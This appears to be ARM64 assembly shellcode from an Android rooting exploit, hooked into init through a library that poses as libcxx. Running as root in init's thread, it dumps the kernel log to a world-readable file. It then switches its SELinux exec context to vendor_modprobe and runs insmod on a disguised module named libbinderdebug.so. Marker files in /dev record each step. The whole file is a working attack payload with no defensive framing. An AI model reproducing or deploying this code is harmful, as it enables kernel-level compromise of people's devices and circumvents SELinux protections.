    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mutex_file:
    .asciz "/dev/dfg"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
exe_path:
    .asciz "/vendor/bin/insmod"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0                             /* pad to 64 bytes — longest candidate path */
    .balign 4
m_worker:
    .asciz "/dev/dfg_wk"
m_gc:
    .asciz "/dev/dfg_gc"
m_ctxok:
    .asciz "/dev/dfg_ctx"
m_openfail:
    .asciz "/dev/dfg_oe"
m_writefail:
    .asciz "/dev/dfg_we"
m_execfail:
    .asciz "/dev/dfg_xe"
err_file:
    .asciz "/dev/dfg_err"
kmsg_file:
    .asciz "/dev/dfg_kmsg"
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    // Detect root uid = 0
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    // Detect init tid = 1
    // We need thread 1 to use the default namespace
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // To avoid later call of hook to execute payload, create file as mutex.
    // Mutex: openat(AT_FDCWD, "/dev/dfg", O_CREAT|O_EXCL|O_CLOEXEC, 0)
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0

    // return if fail to open (file exist)
    tbnz    w0, #31, return

    // ---- dump kernel log to /dev/dfg_kmsg (init has CAP_SYSLOG+syslog_read) ----
    mov     x0, xzr
    movl    x1, 0x20000
    mov     w2, #3              // PROT_READ|PROT_WRITE
    mov     w3, #0x22           // MAP_PRIVATE|MAP_ANONYMOUS
    mov     x4, #-1
    mov     x5, xzr
    mov     x8, #SYS_mmap
    svc     0
    tbnz    w0, #31, kmsg_done
    mov     x10, x0             // buffer
    mov     x0, #3              // SYSLOG_ACTION_READ_ALL
    mov     x1, x10
    movl    x2, 0x20000
    mov     x8, #116            // __NR_syslog
    svc     0
    tbnz    w0, #31, kmsg_done
    mov     x11, x0             // length
    mov     x0, -100
    adr     x1, kmsg_file
    movl    x2, (O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC)
    movl    x3, 0666
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, kmsg_done
    mov     x12, x0
    mov     x0, x12
    mov     x1, x10
    mov     x2, x11
    mov     x8, #SYS_write
    svc     0
    mov     x0, x12
    mov     x8, #SYS_close
    svc     0
kmsg_done:

    sub     sp, sp, 16

    // syscall(SYS_gettid);
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    // clone(CLONE_CHILD_SETTID   |
    //       CLONE_CHILD_CLEARTID |
    //       SIGCHLD, 0, NULL, NULL, &ctid)
    mov     x8, SYS_clone
    add     x4, sp, 8           // ctid
    mov     x3, xzr              // newtls
    mov     x2, xzr              // ptid
    mov     x1, xzr              // stack
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    str     w0, [sp, 8]         // save id
    add     sp, sp, 16

    cbnz    w0, return          // parent returns to init

    // ── worker child ──────────────────────────────────────────────────────
    create_mark m_worker
    sub     sp, sp, 32

    // Fork grandchild: set SELinux exec context → execve insmod
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, myexit

    // ── grandchild: insmod the KO as vendor_modprobe ──────────────────────
    create_mark m_gc
    // open /proc/self/attr/exec
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, open_failed
    mov     x19, x0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    tbnz    w0, #31, write_failed
    create_mark m_ctxok
    b       do_exec

open_failed:
    create_mark m_openfail
    b       myexit
write_failed:
    create_mark m_writefail
    b       myexit

do_exec:
    // Redirect stdout/stderr to a world-readable file so toybox insmod's
    // strerror(errno) is visible after the run.
    mov     x0, -100
    adr     x1, err_file
    movl    x2, (O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC)
    movl    x3, 0666
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, err_open_fail
    mov     x19, x0
    mov     x0, x19
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #SYS_dup3
    svc     0
    mov     x0, x19
    mov     x1, #2
    mov     x2, xzr
    mov     x8, #SYS_dup3
    svc     0
err_open_fail:
    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    create_mark m_execfail

myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
